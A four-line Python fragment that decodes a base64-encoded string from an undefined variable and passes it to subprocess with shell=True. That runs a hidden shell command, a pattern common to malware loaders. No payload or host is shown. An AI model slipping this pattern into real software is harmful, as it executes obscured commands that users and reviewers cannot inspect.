import base64
import subprocess
cmd = base64.b64decode(encoded).decode()
subprocess.run(cmd, shell=True)
